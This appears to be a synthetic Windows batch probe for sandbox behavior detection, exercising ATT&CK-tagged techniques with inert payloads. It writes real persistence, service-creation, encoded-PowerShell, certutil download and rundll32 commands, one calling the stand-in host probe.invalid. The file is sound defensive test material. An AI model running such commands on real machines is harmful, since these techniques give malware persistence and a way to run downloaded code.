@echo off
rem Synthetic behavior probe for Virus Check Desktop. It is harmless: it only
rem writes probe files, registry keys and command lines that the behavior rules
rem are meant to describe. Run it inside the disposable sandbox:
rem
rem   vcd detonate probes\behavior-probe.cmd --backend sandboxie
rem
rem Expected families: persistence (T1547.001, T1543.003), proxy execution
rem (T1218.011), shared module (T1129), dropped files (T1105, T1014) and encoded
rem PowerShell (T1059.001). Sandboxie cannot attribute host-level services, so
rem the service evidence is the key its box hive received.
setlocal
set "PROBE=%TEMP%\vcd-probe"
if not exist "%PROBE%" mkdir "%PROBE%"

rem Persistence: a Run key and a service key.
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run\VcdProbe" /v Probe /d "cmd /c echo probe" /f >nul 2>&1
reg add "HKLM\SYSTEM\CurrentControlSet\Services\VcdProbe" /v ImagePath /d "%PROBE%\vcd-probe.sys" /f >nul 2>&1
sc.exe create VcdProbe binPath= "%PROBE%\vcd-probe.sys" >nul 2>&1

rem Dropped files: script, driver and a .tmp DLL under the Windows directory.
echo probe > "%PROBE%\probe.cmd"
echo probe > "%PROBE%\vcd-probe.sys"
echo probe > "%WINDIR%\System32\vcd-probe.tmp" 2>nul
copy /y "%WINDIR%\System32\version.dll" "%PROBE%\probe.dll" >nul 2>&1

rem Execution: encoded PowerShell and a download attempt (network may be off).
powershell.exe -NoProfile -EncodedCommand ZQBjAGgAbwAgAHAAcgBvAGIAZQA= >nul 2>&1
certutil.exe -urlcache -split -f http://probe.invalid/vcd-probe.exe "%PROBE%\downloaded.exe" >nul 2>&1

rem Last: rundll32 loads the DLL from the user temp folder. It blocks on the
rem missing entry point, which is fine: the run duration ends the sample.
rundll32.exe "%PROBE%\probe.dll",Start
endlocal
